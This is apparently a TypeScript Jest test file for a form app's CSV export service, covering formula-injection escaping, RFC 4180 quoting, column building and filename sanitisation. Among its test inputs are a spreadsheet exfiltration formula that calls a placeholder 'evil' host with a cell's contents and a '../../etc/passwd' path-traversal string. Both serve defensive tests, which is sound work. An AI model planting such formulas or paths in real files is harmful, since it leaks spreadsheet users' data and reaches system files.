import { parse } from 'node:path';

import { CsvExportService, sanitizeFilename } from './csv-export.service';
import type { Submission } from './entities/submission.entity';
import type {
  FormField,
  PublishedSnapshot,
} from '../forms/types/form-schema.types';

/**
 * PRD §9 and PRD §15: "CSV escaping/formula protection and ownership checks
 * pass." The ownership half lives in SubmissionsService; this covers the
 * rendering half, which is pure and needs no database.
 */
describe('CsvExportService', () => {
  const csv = new CsvExportService();

  const snapshot = (fields: FormField[]): PublishedSnapshot => ({
    schemaVersion: 1,
    title: 'Form',
    description: null,
    fields,
    submitText: 'Submit',
    successMessage: 'Thanks.',
    publishedAt: '2026-01-01T00:00:00.000Z',
  });

  const row = (
    id: string,
    fields: FormField[],
    answers: Record<string, string | string[]>,
    createdAt = '2026-01-01T00:00:00.000Z',
  ): Submission =>
    ({
      id,
      formId: 'form-1',
      answers,
      schemaSnapshot: snapshot(fields),
      publicationVersion: 1,
      createdAt: new Date(createdAt),
    }) as Submission;

  const text = (id: string, label: string): FormField => ({
    id,
    type: 'text',
    label,
    required: false,
  });

  describe('escapeCell — formula injection (PRD §9)', () => {
    it.each(['=', '+', '-', '@', '\t', '\r'])(
      'neutralises a cell beginning %j with a leading tab',
      (lead) => {
        // The tab goes before the dangerous character. A cell that also needs
        // RFC 4180 quoting ends up as "\t… — still neutralised, since the
        // spreadsheet sees the tab first.
        expect(/^"?\t/.test(csv.escapeCell(`${lead}DANGER`))).toBe(true);
      },
    );

    it('neutralises a real exfiltration payload', () => {
      const attack = '=HYPERLINK("http://evil/?"&A1,"Click")';

      expect(csv.escapeCell(attack)).toContain('\t=HYPERLINK');
    });

    it('leaves an ordinary value untouched', () => {
      expect(csv.escapeCell('Ada')).toBe('Ada');
    });
  });

  describe('escapeCell — RFC 4180', () => {
    it('quotes and doubles inner quotes', () => {
      expect(csv.escapeCell('say "hi"')).toBe('"say ""hi"""');
    });

    it.each([
      ['a,b', '"a,b"'],
      ['a\nb', '"a\nb"'],
      // No tab here: the \r is mid-string, so it is a quoting concern only.
      ['a\rb', '"a\rb"'],
    ])('quotes %j', (input, expected) => {
      expect(csv.escapeCell(input)).toBe(expected);
    });

    it('joins a checkbox list', () => {
      expect(csv.escapeCell(['a', 'b'])).toBe('a; b');
    });

    it.each([null, undefined])('renders %s as empty', (value) => {
      expect(csv.escapeCell(value)).toBe('');
    });
  });

  describe('buildColumns', () => {
    it('unions field ids across snapshots, so a republish loses nothing', () => {
      const rows = [
        row('r1', [text('a', 'A')], { a: '1' }),
        row('r2', [text('b', 'B')], { b: '2' }),
      ];

      expect(csv.buildColumns(rows).map((column) => column.id)).toEqual([
        'a',
        'b',
      ]);
    });

    it('keeps the first label seen when one field was renamed', () => {
      const rows = [
        row('r1', [text('a', 'Old name')], { a: '1' }),
        row('r2', [text('a', 'New name')], { a: '2' }),
      ];

      expect(csv.buildColumns(rows)[0].header).toBe('Old name');
    });

    it('disambiguates duplicate labels with a short id suffix', () => {
      const fields = [text('fld_one', 'Note'), text('fld_two', 'Note')];

      expect(
        csv.buildColumns([row('r1', fields, {})]).map((c) => c.header),
      ).toEqual(['Note (ld_one)', 'Note (ld_two)']);
    });
  });

  describe('render', () => {
    it('emits a header row even with no submissions (PRD §9)', () => {
      expect(csv.render([])).toBe('Response ID,Submitted at (UTC)\n');
    });

    it('translates option ids through EACH row’s own snapshot', () => {
      const choice = (label: string): FormField => ({
        id: 'c',
        type: 'multiple_choice',
        label: 'Pick',
        required: false,
        options: [{ id: 'opt_a', label }],
      });

      const output = csv.render([
        row('r1', [choice('A')], { c: 'opt_a' }),
        row('r2', [choice('Alpha')], { c: 'opt_a' }),
      ]);

      const [, first, second] = output.trim().split('\n');
      expect(first.endsWith(',A')).toBe(true);
      expect(second.endsWith(',Alpha')).toBe(true);
    });

    it('falls back to the raw id when an option vanished from the snapshot', () => {
      const orphan = {
        id: 'c',
        type: 'multiple_choice',
        label: 'Pick',
        required: false,
        options: [],
      } as unknown as FormField;

      expect(csv.render([row('r1', [orphan], { c: 'opt_gone' })])).toContain(
        'opt_gone',
      );
    });

    it('leaves a cell empty when a row has no answer for a column', () => {
      const output = csv.render([
        row('r1', [text('a', 'A'), text('b', 'B')], { a: '1' }),
      ]);

      expect(output.trim().split('\n')[1].endsWith(',1,')).toBe(true);
    });
  });

  describe('sanitizeFilename', () => {
    it.each([
      ['Feedback', 'Feedback'],
      ['My "form", 2026', 'My form 2026'],
      ['../../etc/passwd', 'etcpasswd'],
      ['a\nb', 'ab'],
      ['!!!', 'responses'],
      ['', 'responses'],
    ])('%j -> %j', (input, expected) => {
      expect(sanitizeFilename(input)).toBe(expected);
    });

    it('caps the length so a long title cannot bloat the header', () => {
      expect(sanitizeFilename('x'.repeat(200))).toHaveLength(60);
    });

    it('never produces a path separator', () => {
      expect(parse(sanitizeFilename('a/b\\c')).dir).toBe('');
    });
  });
});
